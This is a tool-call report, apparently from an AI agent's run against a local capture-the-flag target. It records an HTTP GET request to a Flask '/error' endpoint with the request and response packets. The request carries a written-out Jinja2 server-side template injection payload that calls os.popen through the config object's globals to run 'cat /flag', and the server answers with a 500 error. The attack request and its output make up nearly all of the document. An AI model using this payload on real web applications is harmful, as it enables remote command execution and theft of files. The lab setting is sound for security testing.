# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_config_globals_rce
- **Call ID**: 3EL7DafRA9vwRK2cJ9aamt2YrpY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: flag
method: GET
query-params: error_type={{config.__class__.__init__.__globals__['os']['popen']('cat /flag').read()}}&error_message=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/error)
[info] request packet (391 bytes):
GET /error?error_type=%7B%7Bconfig.__class__.__init__.__globals__%5B%27os%27%5D%5B%27popen%27%5D%28%27cat+%2Fflag%27%29.read%28%29%7D%7D&error_message=test HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 198ns, connect: 135.816µs, server: 2.843745ms, total: 3.242271ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:391] saved to /home/djx/yakit-projects/temp/http-request-2070847234.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-4205910768.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 05:24:36 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
